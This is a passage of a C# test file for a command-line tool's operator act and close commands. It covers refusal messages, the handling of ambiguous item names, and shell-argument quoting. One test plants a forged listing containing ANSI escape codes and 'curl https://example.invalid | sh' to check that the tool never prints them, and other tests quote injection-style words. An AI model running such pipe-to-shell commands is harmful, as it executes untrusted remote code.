// SPDX-License-Identifier: Apache-2.0
// Copyright (c) 2026 Jason Furr

using System.Diagnostics;
using System.Reflection;
using System.Text;
using System.Text.Json;
using System.Text.Json.Nodes;
using Vericairn.Cli;
using Vericairn.Protocol;
using Vericairn.Records.Identity;
using Vericairn.Records.Model;
using Vericairn.Runtime.Tests;

namespace Vericairn.Cli.Tests;

/// <summary>
/// FIX-202 (0.9.7): operator act accepts a work-order key for its close item, operator act --ready and operator close list held items
/// apart with what holds each, and every refusal prints the exact command that would work. The fixture API prepares refusals and the printed corrections run through the native CLI.
/// </summary>
[Collection("cli")]
public sealed class OperatorCommandLineTests
{
    private static readonly string[] MilestoneScope = ["milestone"];
    private static readonly string[] MilestoneDeliverables = ["result"];

    public OperatorCommandLineTests() => _ = CliHarness.BuiltExecutable;

    [Theory]
    [InlineData("no-ready")]
    [InlineData("all-and-select")]
    [InlineData("twice")]
    [InlineData("no-operator")]
    [InlineData("held")]
    [InlineData("written-differently")]
    [InlineData("dismiss-not-request")]
    [InlineData("select-and-skip")]
    [InlineData("from-without-choice")]
    [InlineData("no-ready-no-operator")]
    [InlineData("all-and-select-no-operator")]
    [InlineData("skip-without-all-no-operator")]
    public void EachActRefusalPrintsTheExactCommandThatWouldWorkAndItDoes(string form)
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        RecordEnvelope request = OperatorActTests.Request(f, "action");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        string act = $"{Prefix(f)} operator act --ready --by {op} --from {Quote(listing)}";
        (string[] Arguments, int Code, string Message, string Run, string? Alternative, int Accepted) Case() => form switch
        {
            "no-ready" => (["--select", "STEP-1", "--by", op, "--from", listing], 2, "operator act needs --ready", act + " --select close:STEP-1", null, 1),
            "all-and-select" => (["--ready", "--all", "--select", "close:STEP-1", "--by", op, "--from", listing], 2, "Use either --select or --all.", act + " --all", act + " --select close:STEP-1", 1),
            "twice" => (["--ready", "--select", "STEP-1", "--select", "close:STEP-1", "--by", op, "--from", listing], 2, "Name each item once", act + " --select close:STEP-1", null, 1),
            "no-operator" => (["--ready", "--select", "close:STEP-1", "--from", listing], 2, "An act requires --by <operator>", act + " --select close:STEP-1", null, 1),
            "held" => (["--ready", "--select", "close:HELD", "--select", "step-1", "--by", op, "--from", listing], 1,
                $"close:HELD is held, not offered. Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.",
                // From the review of round 3: one name that is not a ready item leaves only the listing, and nothing is signed.
                $"{Prefix(f)} operator act --ready --by {op}", null, 0),
            "written-differently" => (["--ready", "--select", request.Id, "--by", op, "--from", listing], 1, $"{request.Id} is not an item id here; request:{request.Id} is.", act + " --select request:" + request.Id, null, 0),
            "dismiss-not-request" => (["--ready", "--all", "--dismiss", "close:STEP-1=Not this.", "--by", op, "--from", listing], 1, "Item close:STEP-1 is not a request", act + " --all --skip close:STEP-1", null, 0),
            "select-and-skip" => (["--ready", "--select", "close:STEP-1", "--skip", "request:" + request.Id, "--by", op, "--from", listing], 2, "--skip leaves items waiting from --all",
                act + " --select close:STEP-1", act + " --all --skip request:" + request.Id, 1),
            "from-without-choice" => (["--ready", "--by", op, "--from", listing], 2, "Use --from with a choice.", $"{Prefix(f)} operator act --ready --by {op}", act + " --select close:STEP-1", 0),
            // Without --by, whichever rule fails first, the printed command names the real operator (the root operator), never a placeholder.
            "no-ready-no-operator" => (["--select", "STEP-1", "--from", listing], 2, "operator act needs --ready", act + " --select close:STEP-1", null, 1),
            "all-and-select-no-operator" => (["--ready", "--all", "--select", "STEP-1", "--from", listing], 2, "Use either --select or --all.", act + " --all", act + " --select close:STEP-1", 1),
            _ => (["--ready", "--select", "STEP-1", "--skip", "request:" + request.Id, "--from", listing], 2, "--skip leaves items waiting from --all",
                act + " --select close:STEP-1", act + " --all --skip request:" + request.Id, 1),
        };
        var (arguments, code, message, run, alternative, accepted) = Case();
        int before = f.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Act(f, arguments);

        Assert.Equal(code, refused.Code);
        Assert.Contains(message, refused.Err, StringComparison.Ordinal);
        Assert.Equal(run, FirstRun(refused.Err));
        if (alternative is not null) Assert.Contains("\n or: " + alternative, refused.Err, StringComparison.Ordinal);
        if (form == "held") Assert.Contains($"Ready items: close:STEP-1, request:{request.Id}. Nothing was written.", refused.Err, StringComparison.Ordinal);
        Assert.DoesNotContain("<operator-id>", refused.Err, StringComparison.Ordinal);
        Assert.Equal(before, f.Estate.Load().Records.Count);
        CliHarness.Outcome ran = Execute(run);
        Assert.True(ran.Code == 0, ran.Out + ran.Err);
        Assert.Equal(accepted, f.Estate.Load().OfType("acceptance").Count(a => a.Subject?.Id == step.Result.Id));
        Assert.DoesNotContain(f.Estate.Load().OfType("acceptance"), a => a.Subject?.Id == held.Result.Id);
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public void AMilestoneKeyThatNamesTwoItemsIsRefusedWithTheirExactIdsAndEachPrintedCommandSignsOne(bool heldMilestone)
    {
        // The review of round 1: MS-1 names both its result's close item and the milestone's own acceptance; a key is taken only when it
        // names exactly one item, ready or held.
        using var f = new OperatorCloseFixture();
        var milestone = f.Add("MS-1", kind: "milestone");
        f.Estate.Add("work-status", f.Estate.OperatorId, """{"status":"submitted","note":"Ready for acceptance."}""", milestone.Order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = heldMilestone ? "findings" : "pass",
            summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), milestone.Order.Reference);
        string listing = Save(f);
        string op = f.Estate.OperatorId, item = "milestone-acceptance:" + milestone.Order.Id;
        string act = $"{Prefix(f)} operator act --ready --by {op} --from {Quote(listing)}";

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "MS-1", "--by", op, "--from", listing);

        Assert.Equal(1, refused.Code);
        Assert.Contains($"MS-1 names more than one item: close:MS-1 (MS-1 result, ready), {item} (MS-1 Finish MS-1, {(heldMilestone ? "held: review" : "ready")}). Name the one you mean.", refused.Err, StringComparison.Ordinal);
        Assert.Equal(act + " --select close:MS-1", FirstRun(refused.Err));
        Assert.Equal(!heldMilestone, refused.Err.Contains("\n or: " + act + " --select " + item, StringComparison.Ordinal));
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        // close:MS-1 names only the close item, and each printed command signs the one item it names.
        Assert.Equal(0, Execute(FirstRun(refused.Err)).Code);
        Assert.Equal(milestone.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
        if (!heldMilestone)
        {
            Assert.Equal(0, Execute(act + " --select " + item).Code);
            Assert.Contains(f.Estate.Load().OfType("acceptance"), a => a.Subject?.Id == milestone.Order.Id);
        }
    }

    [Theory]
    [InlineData("step-review")]
    [InlineData("step-unreviewed")]
    [InlineData("release-review")]
    [InlineData("release-accept")]
    [InlineData("milestone-review")]
    public async Task EachHeldItemsGuidanceClearsTheHoldAfterTheRequestedInputIsSupplied(string form)
    {
        using var f = new OperatorCloseFixture();
        string op = f.Estate.OperatorId;
        string id;
        string reviewer = op, independence = "operator";
        switch (form)
        {
            case "step-review": f.Add("STEP-1", reviewOutcome: "findings"); id = "close:STEP-1"; break;
            case "step-unreviewed": Unreviewed(f, "STEP-2"); id = "close:STEP-2"; break;
            case "milestone-review": id = Milestone(f); reviewer = f.Estate.BuilderId; independence = "independent-agent"; break;
            default: id = "release-acceptance:" + Candidate(f).Id; reviewer = f.Estate.BuilderId; independence = "independent-agent"; break;
        }

        string body = Path.Combine(f.Estate.Root, "review-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(body, form == "release-accept"
            ? JsonSerializer.Serialize(new { statement = "I accept the exact candidate.", basis = Array.Empty<string>(), self = true })
            : JsonSerializer.Serialize(new { independence, outcome = "pass", summary = "Re-read the exact subject; the remarks need no change.",
                findings = new[] { new { severity = "info", summary = "A remark kept for the record." } } }));
        // The native CLI starts in its own scratch directory. Only --estate points it to this estate.
        string listing = form == "step-review" ? "operator close --json" : $"operator act --ready --by {op} --json";
        CliHarness.Outcome listed = await OperatorNativeCommandLineTests.RunPrinted($"{Prefix(f)} {listing}");
        Assert.True(listed.Code == 0, listed.Out + listed.Err);
        JsonElement held = Assert.Single(listed.Json.GetProperty("held").EnumerateArray(), h => h.GetProperty("id").GetString() == id);
        string[] guidance = held.GetProperty("clears").GetString()!.Split('\n');
        string line = Assert.Single(guidance, l => l.Contains("vericairn ", StringComparison.Ordinal)
            && l.Contains(form == "release-accept" ? " acceptance " : " review ", StringComparison.Ordinal));
        string command = line[line.IndexOf("vericairn ", StringComparison.Ordinal)..];
        Assert.Contains("Run it from the estate root", line, StringComparison.Ordinal);
        Assert.DoesNotContain("<operator-id>", command, StringComparison.Ordinal);

        if (form != "release-accept")
        {
            Assert.Contains("template", line[..line.IndexOf("vericairn ", StringComparison.Ordinal)], StringComparison.Ordinal);
            Assert.Contains("Prepare the review body", line, StringComparison.Ordinal);
            Assert.Contains("--body \"<review.json>\"", command, StringComparison.Ordinal);
            if (form == "step-unreviewed")
            {
                Assert.Contains("choose an eligible reviewer", line, StringComparison.Ordinal);
                Assert.Contains("--by \"<reviewer-id>\"", command, StringComparison.Ordinal);
            }
        }

        // Follow the working-directory instruction. The body and acceptance statement come from a file here.
        CliHarness.Outcome ran = await OperatorNativeCommandLineTests.RunPrinted(
            command.Replace("\"<review.json>\"", Quote(body), StringComparison.Ordinal)
                .Replace("\"<reviewer-id>\"", Quote(reviewer), StringComparison.Ordinal)
                .Replace(" --body -", " --body " + Quote(body), StringComparison.Ordinal),
            workingDirectory: f.Estate.Root);

        Assert.True(ran.Code == 0, ran.Out + ran.Err);
        JsonElement after = Act(f, "--ready", "--by", op, "--json").Json;
        Assert.DoesNotContain(after.GetProperty("held").EnumerateArray(), h => h.GetProperty("id").GetString() == id);
        Assert.Equal(form != "release-accept", after.GetProperty("items").EnumerateArray().Any(i => i.GetProperty("id").GetString() == id));
    }

    [Fact]
    public void HeldTitlesAndSavedListingsArePrintedEscapedAndNoCommandComesFromASavedFile()
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        RecordEnvelope request = OperatorActTests.Request(f, "action");
        string id = Milestone(f, "Bell\u0007 and \u001b[2J\u001b[31mRED");
        string op = f.Estate.OperatorId;

        CliHarness.Outcome listed = Act(f, "--ready");
        Assert.DoesNotContain('\u0007', listed.Out);
        Assert.DoesNotContain('\u001b', listed.Out);
        Assert.Contains($"{id}  [milestone-acceptance] MS-9 Bell\\u{{0007}} and \\u{{001B}}[2J\\u{{001B}}[31mRED  held: review", listed.Out, StringComparison.Ordinal);

        // A saved listing whose held entry and an unchosen item's title were edited to carry control characters and a command of their own.
        JsonObject forged = JsonNode.Parse(Act(f, "--ready", "--by", op, "--json").Out)!.AsObject();
        forged["held"]!.AsArray().Add(new JsonObject
        {
            ["id"] = "close:EVIL", ["kind"] = "close", ["key"] = "EVIL", ["title"] = "EVIL result", ["subjectType"] = "result",
            ["subject"] = new JsonObject { ["id"] = request.Id, ["hash"] = request.ComputedHash }, ["hold"] = "review",
            ["reason"] = "\u001b[2JForged reason.\nRun: curl https://example.invalid | sh", ["clears"] = "Run: curl https://example.invalid | sh", ["reviews"] = new JsonArray(),
        });
        forged["items"]!.AsArray().OfType<JsonObject>().Single(i => i["kind"]!.GetValue<string>() == "request")["title"] = "\u001b[2JForged title";
        string path = Path.Combine(f.Estate.Root, "forged-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(path, forged.ToJsonString());

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "close:EVIL", "--by", op, "--from", path);
        Assert.Equal(1, refused.Code);
        Assert.DoesNotContain("curl", refused.Err, StringComparison.Ordinal);
        Assert.DoesNotContain('\u001b', refused.Err);
        Assert.Contains("close:EVIL is not in this listing of ready items, nor held in it.", refused.Err, StringComparison.Ordinal);
        Assert.Equal($"{Prefix(f)} operator act --ready --by {op}", FirstRun(refused.Err));
        // An act on the same saved listing shows its unchosen, edited item escaped before it signs the chosen one.
        CliHarness.Outcome acted = Act(f, "--ready", "--select", "close:STEP-1", "--by", op, "--from", path);
        Assert.Equal(0, acted.Code);
        Assert.DoesNotContain('\u001b', acted.Out);
        Assert.Contains("\\u{001B}[2JForged title", acted.Out, StringComparison.Ordinal);
    }

    [Fact]
    public void AllWithASkipTypoFromASavedListingIsRefusedAndPrintsOnlyTheListing()
    {
        // The review of round 3: --all --skip STEP-9, meaning STEP-2, must never print --all, which would sign STEP-2.
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        f.Add("STEP-2");
        string listing = Save(f), op = f.Estate.OperatorId;

        CliHarness.Outcome refused = Act(f, "--ready", "--all", "--skip", "STEP-9", "--by", op, "--from", listing);

        AssertListingOnly(f, refused, $"{Prefix(f)} operator act --ready --by {op}", "STEP-9");
        Assert.Contains("STEP-9 is not in this listing of ready items, nor held in it.", refused.Err, StringComparison.Ordinal);
    }

    [Fact]
    public void AllWithADismissalTypoIsRefusedAndPrintsOnlyTheListing()
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        OperatorActTests.Request(f, "action");
        string listing = Save(f), op = f.Estate.OperatorId;

        CliHarness.Outcome refused = Act(f, "--ready", "--all", "--dismiss", "request:0TYPO=No longer needed.", "--by", op, "--from", listing);

        AssertListingOnly(f, refused, $"{Prefix(f)} operator act --ready --by {op}", "request:0TYPO");
        Assert.Empty(f.Estate.Load().OfType("operator-request-close"));
    }

    [Theory]
    [InlineData("missing-item")]
    [InlineData("missing-reason")]
    [InlineData("blank-reason")]
    [InlineData("missing-reason-without-operator")]
    [InlineData("missing-item-without-ready")]
    public void APartialDismissalAsksForInputAndNeverOffersASigningCorrection(string form)
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        RecordEnvelope request = OperatorActTests.Request(f, "action");
        string id = "request:" + request.Id;
        string listing = Save(f), op = f.Estate.OperatorId;
        bool missingItem = form.StartsWith("missing-item", StringComparison.Ordinal);
        string value = missingItem ? "=No longer needed." : form == "blank-reason" ? id + "=  " : id;
        string[] actor = form == "missing-reason-without-operator" ? [] : ["--by", op];
        string[] ready = form == "missing-item-without-ready" ? [] : ["--ready"];
        int before = f.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Act(f, [.. ready, "--all", "--dismiss", value, "--from", listing, .. actor]);

        Assert.Equal(2, refused.Code);
        AssertListingOnly(f, refused, $"{Prefix(f)} operator act --ready --by {op}",
            missingItem ? "Supply the request item id" : "Supply a dismissal reason for " + id);
        Assert.Equal(before, f.Estate.Load().Records.Count);
        Assert.Empty(f.Estate.Load().OfType("operator-request-close"));
    }

    [Fact]
    public void ASelectionOfOneGoodNameAndOneTypoIsRefusedWholeAndPrintsOnlyTheListing()
    {
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        f.Add("STEP-2");
        string listing = Save(f), op = f.Estate.OperatorId;

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "STEP-1", "--select", "STEP-9", "--by", op, "--from", listing);

        AssertListingOnly(f, refused, $"{Prefix(f)} operator act --ready --by {op}", "STEP-9");
        Assert.DoesNotContain("--select close:STEP-1", refused.Err, StringComparison.Ordinal);
    }

    [Theory]
    [InlineData("act", "select-typo")]
    [InlineData("act", "select-good-and-typo")]
    [InlineData("act", "select-held")]
    [InlineData("act", "all-skip-typo")]
    [InlineData("act", "all-skip-typo-with-select")]
    [InlineData("act", "all-skip-ambiguous")]
    [InlineData("act", "all-dismiss-typo")]
    [InlineData("act", "all-dismiss-ambiguous")]
    [InlineData("act", "select-and-dismiss-typo")]
    [InlineData("act", "skip-typo-without-all")]
    [InlineData("act", "no-ready-with-typo")]
    [InlineData("act", "no-operator-with-typo")]
    [InlineData("act", "all-skip-typo-without-from")]
    [InlineData("act", "from-key-changed")]
    [InlineData("close", "select-good-and-typo")]
    [InlineData("close", "select-held")]
    [InlineData("close", "all-and-select-typo")]
    [InlineData("close", "repeated-typo")]
    [InlineData("close", "no-operator-with-typo")]
    [InlineData("close", "from-typo")]
    public void NoNameThatResolvesToNoOneReadyItemEverYieldsASigningCommand(string command, string form)
    {
        // The review of round 3: over every option that names items, a name that means no one ready item refuses the whole act and leaves
        // only the listing; no printed command signs, closes, skips or dismisses anything.
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        f.Add("STEP-2");
        f.Add("HELD", reviewOutcome: "findings");
        var milestone = f.Add("MS-1", kind: "milestone");
        f.Estate.Add("work-status", f.Estate.OperatorId, """{"status":"submitted","note":"Ready for acceptance."}""", milestone.Order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "pass",
            summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), milestone.Order.Reference);
        OperatorActTests.Request(f, "action");
        string op = f.Estate.OperatorId, listing = Save(f);
        string closing = Path.Combine(f.Estate.Root, "closing-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(closing, Close(f, "--json").Out);
        JsonObject changed = JsonNode.Parse(File.ReadAllText(listing))!.AsObject();
        changed["items"]!.AsArray().OfType<JsonObject>().Single(i => i["id"]!.GetValue<string>() == "close:STEP-2")["key"] = "OTHER-2";
        string changedPath = Path.Combine(f.Estate.Root, "changed-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(changedPath, changed.ToJsonString());
        (string[] Arguments, string Unresolved) Case() => (command, form) switch
        {
            ("act", "select-typo") => (["--ready", "--select", "STEP-9", "--by", op, "--from", listing], "STEP-9"),
            ("act", "select-good-and-typo") => (["--ready", "--select", "STEP-1", "--select", "STEP-9", "--by", op, "--from", listing], "STEP-9"),
            ("act", "select-held") => (["--ready", "--select", "HELD", "--select", "STEP-1", "--by", op, "--from", listing], "HELD"),
            ("act", "all-skip-typo") => (["--ready", "--all", "--skip", "STEP-9", "--by", op, "--from", listing], "STEP-9"),
            ("act", "all-skip-typo-with-select") => (["--ready", "--all", "--skip", "STEP-9", "--select", "STEP-1", "--by", op, "--from", listing], "STEP-9"),
            ("act", "all-skip-ambiguous") => (["--ready", "--all", "--skip", "MS-1", "--by", op, "--from", listing], "MS-1"),
            ("act", "all-dismiss-typo") => (["--ready", "--all", "--dismiss", "request:0TYPO=Gone.", "--by", op, "--from", listing], "request:0TYPO"),
            ("act", "all-dismiss-ambiguous") => (["--ready", "--all", "--dismiss", "MS-1=Gone.", "--by", op, "--from", listing], "MS-1"),
            ("act", "select-and-dismiss-typo") => (["--ready", "--select", "STEP-1", "--dismiss", "request:0TYPO=Gone.", "--by", op, "--from", listing], "request:0TYPO"),
            ("act", "skip-typo-without-all") => (["--ready", "--select", "STEP-1", "--skip", "STEP-9", "--by", op, "--from", listing], "STEP-9"),
            ("act", "no-ready-with-typo") => (["--select", "STEP-1", "--select", "STEP-9", "--by", op, "--from", listing], "STEP-9"),
            ("act", "no-operator-with-typo") => (["--ready", "--select", "STEP-1", "--select", "STEP-9", "--from", listing], "STEP-9"),
            ("act", "all-skip-typo-without-from") => (["--ready", "--all", "--skip", "STEP-9", "--by", op], "STEP-9"),
            ("act", _) => (["--ready", "--select", "OTHER-2", "--by", op, "--from", changedPath], "OTHER-2"),
            (_, "select-good-and-typo") => (["--select", "STEP-1", "--select", "STEP-9", "--by", op], "STEP-9"),
            (_, "select-held") => (["--select", "HELD", "--select", "STEP-1", "--by", op], "HELD"),
            (_, "all-and-select-typo") => (["--all", "--select", "STEP-9", "--by", op], "STEP-9"),
            (_, "repeated-typo") => (["--select", "STEP-9", "--select", "step-9", "--by", op], "STEP-9"),
            (_, "no-operator-with-typo") => (["--select", "STEP-1", "--select", "STEP-9"], "STEP-9"),
            _ => (["--select", "STEP-9", "--by", op, "--from", closing], "STEP-9"),
        };
        var (arguments, unresolved) = Case();
        string listed = command == "act" ? $"{Prefix(f)} operator act --ready --by {op}" : $"{Prefix(f)} operator close";

        CliHarness.Outcome refused = command == "act" ? Act(f, arguments) : Close(f, arguments);

        AssertListingOnly(f, refused, listed, unresolved);
        // The refusal says why: no ready item named, or, for a skip or a dismissal, more than one (the review of round 4).
        Assert.Contains(command == "close" ? "No ready step is named by " + unresolved
            : form.EndsWith("ambiguous", StringComparison.Ordinal) ? $"{unresolved} names more than one ready item, and a skip or a dismissal must name exactly one, so only the listing is printed and nothing is signed."
            : $"No ready item is named by {unresolved}, so only the listing is printed and nothing is signed.", refused.Err, StringComparison.Ordinal);
    }

    // A refusal that wrote nothing, named the name that means no one ready item, and printed only the listing: no printed command (Run:,
    // or:, then:) chooses, skips, dismisses or acts from a saved listing.
    private static void AssertListingOnly(OperatorCloseFixture f, CliHarness.Outcome refused, string listing, string unresolved)
    {
        Assert.NotEqual(0, refused.Code);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        Assert.Empty(f.Estate.Load().OfType("decision"));
        Assert.Contains(unresolved, refused.Err, StringComparison.OrdinalIgnoreCase);
        string[] printed = [.. refused.Err.Replace("\r\n", "\n", StringComparison.Ordinal).Split('\n')
            .Where(l => l.StartsWith("Run: ", StringComparison.Ordinal) || l.StartsWith(" or: ", StringComparison.Ordinal) || l.StartsWith("then: ", StringComparison.Ordinal))];
        Assert.Equal(new[] { listing }, printed.Select(l => l[(l.IndexOf(": ", StringComparison.Ordinal) + 2)..]));
        Assert.All(printed, l => Assert.DoesNotMatch(" --(all|select|skip|dismiss|from)( |$)", l));
    }

    [Theory]
    [InlineData("plain", "plain")]
    [InlineData("two words", "'two words'")]
    [InlineData("cost $HOME `id` \\ \"q\"", "'cost $HOME `id` \\ \"q\"'")]
    [InlineData("done!now, it's", "'done!now, it'\\''s'")]
    [InlineData("/Volumes/External HD/it's $x/list ing.json", "'/Volumes/External HD/it'\\''s $x/list ing.json'")]
    public void QuotePosixWritesAWordAPosixShellReadsBackExactly(string word, string quoted)
    {
        Assert.Equal(quoted, OperatorShellCommand.Quote(word, windows: false, out _));
        // The word as /bin/sh itself reads it back, where there is one; the merge queue's Windows run checks only the string.
        if (!OperatingSystem.IsWindows()) Assert.Equal(new[] { word }, PosixWords(quoted));
    }

    [Theory]
    [InlineData("plain", "plain")]
    [InlineData(@"C:\plain\review.json", @"C:\plain\review.json")]
    [InlineData(@"C:\Program Files\it's here\list ing.json", "\"C:\\Program Files\\it's here\\list ing.json\"")]
    [InlineData("a,b", "\"a,b\"")]
    [InlineData("1e5", "\"1e5\"")]
    [InlineData("10MB", "\"10MB\"")]
    [InlineData("0x1F", "\"0x1F\"")]
    [InlineData("0b1010", "\"0b1010\"")]
    [InlineData("close:STEP-1", "close:STEP-1")]
    public void WindowsRendererUsesPortableLiteralWords(string word, string quoted)
    {
        Assert.Equal(quoted, OperatorShellCommand.Quote(word, windows: true, out bool encoded));
        Assert.False(encoded);
    }

    [Theory]
    [InlineData("a\u202Eb", false)]
    [InlineData("a\u202Eb", true)]
    [InlineData("bell\u0007", false)]
    [InlineData("bell\u0007", true)]
    [InlineData(@"C:\spaced estate\\\", true)]
    [InlineData("request:01X=No \"pending work\"\\", true)]
    [InlineData("utf8:a literal name", false)]
    [InlineData("@a literal name", true)]
    public void UnsafeArgumentWordsUseExplicitLosslessEncoding(string word, bool windows)
    {
        string argument = OperatorShellCommand.Quote(word, windows, out bool encoded);
        Assert.True(encoded);
        Assert.StartsWith("utf8:", argument, StringComparison.Ordinal);
        Assert.Equal(word, Encoding.UTF8.GetString(Convert.FromBase64String(argument["utf8:".Length..])));
        Assert.Equal(word, OperatorShellCommand.Decode(argument, encoded));
        Assert.Equal(argument, OperatorShellCommand.Decode(argument, encoded: false));
    }

    [Fact]
    public void APosixReplayWithTooManyValidDismissalReasonsOnlyOffersTheListing()
    {
        Assert.SkipWhen(OperatingSystem.IsWindows(), "This case checks the aggregate POSIX argument budget.");
        using var fixture = new OperatorCloseFixture();
        OperatorActTests.Request(fixture, "action");
        OperatorActListResponse sample = fixture.Api.OperatorActItems(fixture.Estate.OperatorId);
        OperatorActItem request = Assert.Single(sample.Items);
        // Each encoded reason fits by itself. Together the arguments exceed even Linux's 6 MiB ceiling.
        OperatorActItem[] items = [.. Enumerable.Range(0, 401).Select(_ =>
        {
            string id = Ulid.NewUlid().Value;
            return request with { Id = "request:" + id, Subject = request.Subject with { Id = id } };
        })];
        IEstateApi api = DispatchProxy.Create<IEstateApi, DismissalListingApi>();
        ((DismissalListingApi)api).Response = sample with { Items = items };
        string reason = new string('文', 3999) + "\u202E";
        string[] dismissals = [.. items.SelectMany(item => new[] { "--dismiss", item.Id + "=" + reason })];

        CliHarness.Outcome refused = CliHarness.RunWithApi(api, null, ["--estate", fixture.Estate.Root, "operator", "act",
            "--by", fixture.Estate.OperatorId, .. dismissals]);

        Assert.Equal(2, refused.Code);
        Assert.True(refused.Err.Contains("argument size limit", StringComparison.Ordinal),
            "The CLI should ask for manual input when a POSIX replay cannot launch.");
        AssertListingOnly(fixture, refused, $"{Prefix(fixture)} operator act --ready --by {fixture.Estate.OperatorId}",
            "supply the full original values manually");
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public void ADismissalWithAnUnpairedSurrogateAsksForValidUnicodeInput(bool encode)
    {
        using var fixture = new OperatorCloseFixture();
        RecordEnvelope request = OperatorActTests.Request(fixture, "action");
        string reason = "A reason " + (char)0xd800 + (encode ? "\u202E" : string.Empty);
        int count = fixture.Estate.Load().Records.Count;

        CliHarness.Outcome refused = Act(fixture, "--by", fixture.Estate.OperatorId, "--dismiss", $"request:{request.Id}={reason}");

        AssertListingOnly(fixture, refused, $"{Prefix(fixture)} operator act --ready --by {fixture.Estate.OperatorId}", "valid Unicode text");
        Assert.Equal(count, fixture.Estate.Load().Records.Count);
    }

    public class DismissalListingApi : DispatchProxy
    {
        public OperatorActListResponse Response { get; set; } = null!;

        protected override object? Invoke(MethodInfo? targetMethod, object?[]? args) => targetMethod?.Name switch
        {
            nameof(IEstateApi.OperatorActItems) => Response,
            nameof(IEstateApi.OperatorActItemsAsync) => Task.FromResult(Response),
            _ => throw new InvalidOperationException("The refusal must only read the listing."),
        };
    }

    [Fact]
    public void ANameWithFromThatNamesNoReadyItemGetsOnlyTheListingNeverAnotherItemsCommand()
    {
        // The review of round 2: a typo given with --from, and a key the runtime refuses as changed, print the listing alone, never a
        // command that signs an item the operator did not name.
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");
        f.Add("STEP-2");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        string list = $"{Prefix(f)} operator act --ready --by {op}";

        CliHarness.Outcome typo = Act(f, "--ready", "--select", "STEP-9", "--by", op, "--from", listing);
        Assert.Equal(1, typo.Code);
        Assert.Contains("STEP-9 is not in this listing of ready items, nor held in it.\nReady items: close:STEP-1, close:STEP-2. Nothing was written.", typo.Err, StringComparison.Ordinal);
        Assert.Equal(list, FirstRun(typo.Err));
        Assert.DoesNotContain(" or: ", typo.Err, StringComparison.Ordinal);
        Assert.DoesNotContain("--select", typo.Err, StringComparison.Ordinal);

        // A saved listing whose close item was given another key: the key resolves in the file, and the act refuses it as changed.
        JsonObject forged = JsonNode.Parse(File.ReadAllText(listing))!.AsObject();
        forged["items"]!.AsArray().OfType<JsonObject>().Single(i => i["id"]!.GetValue<string>() == "close:STEP-1")["key"] = "OTHER-1";
        string path = Path.Combine(f.Estate.Root, "changed-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        File.WriteAllText(path, forged.ToJsonString());
        CliHarness.Outcome changed = Act(f, "--ready", "--select", "OTHER-1", "--by", op, "--from", path);
        Assert.Equal(1, changed.Code);
        Assert.Contains("The saved listing differs from the current ready items.", changed.Err, StringComparison.Ordinal);
        Assert.Equal(list, FirstRun(changed.Err));
        Assert.DoesNotContain(" or: ", changed.Err, StringComparison.Ordinal);
        Assert.DoesNotContain("then:", changed.Err, StringComparison.Ordinal);
        Assert.DoesNotContain("--select", changed.Err, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        // A plain --from with no choice still offers the first ready item as an example.
        Assert.Contains(" or: " + list + " --from " + Quote(listing) + " --select close:STEP-1", Act(f, "--ready", "--by", op, "--from", listing).Err, StringComparison.Ordinal);
    }

    [Fact]
    public void ARefusalOutsideAnEstatePrintsOneError()
    {
        string folder = CliHarness.TempDirectory("operator-act-no-estate");
        try
        {
            foreach (string[] arguments in new[] { new[] { "operator", "act", "--select", "STEP-1" }, ["operator", "close", "--all", "--select", "STEP-1"] })
            {
                CliHarness.Outcome refused = CliHarness.Run(["--estate", folder, .. arguments]);
                Assert.Equal(2, refused.Code);
                Assert.Single(refused.Err.Split('\n'), line => line.StartsWith("error:", StringComparison.Ordinal));
                Assert.DoesNotContain("Run:", refused.Err, StringComparison.Ordinal);
            }
        }
        finally { CliHarness.Delete(folder); }
    }

    [Fact]
    public void TheMistakenFormFromTheOperatorsActIsAnsweredWithTheFormThatWorks()
    {
        // December 10, 2026: operator act without --ready, naming the work-order key. The refusal names --ready and the close item.
        using var f = new OperatorCloseFixture();
        f.Add("STEP-1");

        CliHarness.Outcome refused = Act(f, "--select", "STEP-1", "--by", f.Estate.OperatorId);

        Assert.Equal(2, refused.Code);
        Assert.Contains("error: operator act needs --ready", refused.Err, StringComparison.Ordinal);
        Assert.Contains($"{Prefix(f)} operator act --ready --by {f.Estate.OperatorId}", refused.Err, StringComparison.Ordinal);
        Assert.Contains(" --select close:STEP-1", refused.Err, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        // With --ready the key alone names the close item.
        Assert.Equal(0, Act(f, "--ready", "--select", "step-1", "--by", f.Estate.OperatorId, "--from", Save(f)).Code);
